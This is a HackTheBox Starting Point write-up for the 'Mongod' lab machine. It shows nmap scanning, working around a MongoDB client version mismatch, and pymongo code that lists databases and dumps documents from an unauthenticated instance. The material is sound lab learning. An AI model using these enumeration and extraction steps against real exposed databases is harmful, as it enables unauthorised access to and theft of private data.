# Mongod — HackTheBox Starting Point

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/starting-point-tier-0](https://imagitech.online/writeups/hackthebox/starting-point-tier-0)

Mongod introduces NoSQL databases, unauthenticated service interaction, and working around legacy client protocol incompatibilities using custom scripts.

- **Target service:** MongoDB (`27017/tcp`)
- **Key vulnerability:** MongoDB instance is exposed to the network with authentication completely disabled, exposing sensitive databases and documents.

## Enumeration

Scan port 27017 to confirm MongoDB:

```bash
nmap -sV -sC -p 27017 <TARGET_IP>
```

Install the modern MongoDB shell (`mongosh`) if not already present:

```bash
sudo apt install mongodb-mongosh
```

Attempt connection:

```bash
mongosh --host <TARGET_IP> --port 27017
```

## Compatibility Issue & Workaround

Connecting directly with `mongosh` failed because our local client was MongoDB 8.0.34, whereas the remote server reported maximum wire version 6 (MongoDB 3.6). Modern `mongosh` requires at least wire version 8 (MongoDB 4.2+). 

Attempting to run legacy `mongo` binaries failed due to missing older shared libraries:

```text
libcrypto.so.1.0.0
```

Rather than installing legacy libraries into the host OS, we leveraged Python with `pymongo` to bridge the protocol gap.

## Exploitation using PyMongo

Install `pymongo`:

```bash
pip install pymongo
```

Connect and enumerate accessible databases:

```python
from pymongo import MongoClient

client = MongoClient("mongodb://<TARGET_IP>:27017/")

print(client.list_database_names())
# Discovered databases: ['admin', 'config', 'local', 'sensitive_information', 'users']
```

Enumerate collections inside target databases:

```python
for db_name in ['sensitive_information', 'users']:
    db = client[db_name]
    print(f"\nDatabase: {db_name}")
    print(db.list_collection_names())
```

Query and extract documents:

```python
db = client['sensitive_information']

for collection_name in db.list_collection_names():
    print(f"\nCollection: {collection_name}")
    for document in db[collection_name].find().limit(5):
        print(document)
```

> [!TIP]
> **PyMongo Query API Cheatsheet**
> - `MongoClient(uri)`: Establishes the socket connection to MongoDB.
> - `client.list_database_names()`: Lists all accessible database names.
> - `client['db_name']`: Selects a database.
> - `db.list_collection_names()`: Lists tables/collections.
> - `db['collection'].find().limit(N)`: Queries documents with a result limit.

![Mongod Pwned, 150 XP Earned](../../screenshots/mongod-solved.png)
